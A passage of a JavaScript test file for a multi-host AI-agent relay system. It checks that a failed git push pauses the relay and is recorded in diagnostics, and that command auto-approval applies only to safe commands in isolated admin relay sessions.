      hostId: 'mac-air',
      agentId: 'b-http-1',
      lastOutput: '<<<RELAY_HANDOFF {"summary":"提交完成","changed_files":["a.js"],"git_branch":"agent/relay-test","commit_sha":"dead123","build_status":"passed","verification_hint":"npm test"} >>>',
    })

    let sawPushCmd = false
    for (let i = 0; i < 20 && !sawPushCmd; i += 1) {
      await new Promise(r => setTimeout(r, 25))
      const airHost = srv.hub.hosts.get('mac-air')
      const cmds = [...(airHost?.commands || [])]
      if (cmds.length > 0) {
        airHost.commands = []
        for (const c of cmds) {
          if (c.type === 'relay_git_push') {
            sawPushCmd = true
            srv.hub.notifyCommandResultWaiters(c.id, {
              ok: false,
              code: 'GIT_AUTH_REQUIRED',
              error: 'Permission denied (publickey)',
            })
          }
        }
      }
    }

    const compRes = await completionPromise
    assert.equal(sawPushCmd, true)
    assert.equal(compRes.paused, 'HOST_GIT_PUSH_FAILED')
    assert.equal(srv.hub.nativeRelay.store.get(rid).status, RELAY_STATUS.PAUSED_AUTH_OR_ENV)
    // Verifier MUST NOT have received any commands because push failed!
    assert.equal((srv.hub.hosts.get('mac-studio')?.commands || []).length, 0)

    // Query GET /api/relay/tasks/:id/diagnostics
    const diagRes = await api('GET', `/api/relay/tasks/${rid}/diagnostics`)
    assert.equal(diagRes.status, 200)
    assert.equal(diagRes.data.ok, true)
    assert.equal(diagRes.data.diagnostics.summary.hostGitPushFailures, 1)
    assert.equal(diagRes.data.diagnostics.summary.pauseCount, 1)
    assert.ok(diagRes.data.diagnostics.events.some(e => e.code === 'HOST_GIT_PUSH_FAILED'))
    assert.match(diagRes.data.diagnostics.exportText, /黑板黑匣子诊断报告/)
    // Verify exported diagnostic timestamps use local timezone with explicit UTC offset (matching phone clock!)
    assert.match(diagRes.data.diagnostics.exportText, /UTC[+-]\d+/)
  } finally {
    await new Promise(resolve => srv.server.close(resolve))
    fs.rmSync(root, { recursive: true, force: true })
  }
})

test('Case 8 (Audit fixes): HubAgent relay-safe policy isolation (admin vs member) & pairing ignores temporary relay-workspaces clones', async () => {
  const root = mkTmpDir('pa-w1-hubagent-')
  const fakeHome = path.join(root, 'home')
  const dshHome = path.join(root, 'dsh')
  const sharedRoot = path.join(root, 'shared')
  const wtRoot = path.join(fakeHome, 'relay-worktrees', 'pet-med-audit1')
  const mainRepo = path.join(fakeHome, 'pet-med')
  fs.mkdirSync(wtRoot, { recursive: true })
  fs.mkdirSync(mainRepo, { recursive: true })
  fs.mkdirSync(dshHome, { recursive: true })
  fs.mkdirSync(sharedRoot, { recursive: true })

  try {
    // 1. Real HubAgent.registerRelaySafeSession + resolvePolicyStoreForSession
    const agent = new HubAgent({
      bridge: { executeHubCommand: async () => ({ ok: false }) },
      config: {
        hubUrl: 'http://127.0.0.1:9999',
        hubToken: 'tok-audit',
        hostId: 'mac-air',
        hostName: 'MacBook Air',
        dshHome,
        defaultWorkspace: mainRepo,
        sharedWorkspacesRoot: sharedRoot,
      },
      logger: { log() {}, warn() {}, error() {} },
    })

    // Registering non-isolated repo path MUST fail
    assert.equal(
      agent.registerRelaySafeSession('bad-sess', {
        fromRelay: true,
        relayAutoApproveSafe: true,
        relayWorktreeRoot: mainRepo,
      }, fakeHome),
      false,
    )

    // Registering member-owned session MUST fail even with isolated path
    assert.equal(
      agent.registerRelaySafeSession('mem:mem_wife:s1', {
        fromRelay: true,
        relayAutoApproveSafe: true,
        relayWorktreeRoot: wtRoot,
        ownerMemberId: 'mem_wife',
      }, fakeHome),
      false,
    )

    // Registering valid admin isolated relay session MUST succeed & inject relayIsolatedRoot
    assert.equal(
      agent.registerRelaySafeSession('agy-relay-b1', {
        fromRelay: true,
        relayAutoApproveSafe: true,
        relayWorktreeRoot: wtRoot,
        relayId: 'rly-audit1',
      }, fakeHome),
      true,
    )
    const relayPolicyCtx = agent.resolvePolicyStoreForSession('agy-relay-b1')
    assert.equal(relayPolicyCtx.relayIsolatedRoot, wtRoot)
    const decSafe = relayPolicyCtx.policyStore.evaluateApproval({
      harness: 'antigravity-ide',
      conversationId: 'agy-relay-b1',
      toolName: 'run_command',
      commandLine: 'git commit -m "fix(ui): clean padding"',
      cwd: wtRoot,
    })
    assert.equal(decSafe.autoApprove, true)
    assert.equal(decSafe.autoReason, 'relay_isolated_safe')

    const decDanger = relayPolicyCtx.policyStore.evaluateApproval({
      harness: 'antigravity-ide',
      conversationId: 'agy-relay-b1',
      toolName: 'run_command',
      commandLine: 'git push origin main',
      cwd: wtRoot,
    })
    assert.equal(decDanger.autoApprove, false)

    // Regular non-relay admin session stays strict (zero bleed!)
    const regularCtx = agent.resolvePolicyStoreForSession('agy-regular-1')
    const decRegular = regularCtx.policyStore.evaluateApproval({
      harness: 'antigravity-ide',
      conversationId: 'agy-regular-1',
      toolName: 'run_command',
      commandLine: 'npm test',
      cwd: mainRepo,
    })
    assert.equal(decRegular.autoApprove, false)

    // 2. recommendPairing MUST ignore temporary ~/relay-workspaces/... folders from earlier relays!
    const hostA = makeFakeHostRecord('mac-air', 'MacBook Air', { cwd: '/Users/cc/pet-med' })
    const hostB = makeFakeHostRecord('mac-studio', 'Mac Studio', {
      cwd: '/Users/cc/other-proj',
      tasks: [
        { id: 'v-old-1', title: '[接力·验收] 老任务', harness: 'antigravity-ide', project: 'pet-med', cwd: '/Users/cc/relay-workspaces/pet-med-old1', status: 'idle' },
      ],
    })
    const hub = createMockHub({ hosts: [hostA, hostB] })
    const engine = new NativeRelayEngine({ hub })
    const plan = engine.recommendPairing({
      builderHostId: 'mac-air',
      cwd: '/Users/cc/pet-med',
      project: 'pet-med',
      harness: 'antigravity-ide',
    })
    const studioInfo = plan.hosts.find(h => h.hostId === 'mac-studio')
    assert.equal(studioInfo.hasMatchingProject, false)
    assert.equal(studioInfo.autoClonePlanned, true)
  } finally {
    fs.rmSync(root, { recursive: true, force: true })
  }
})
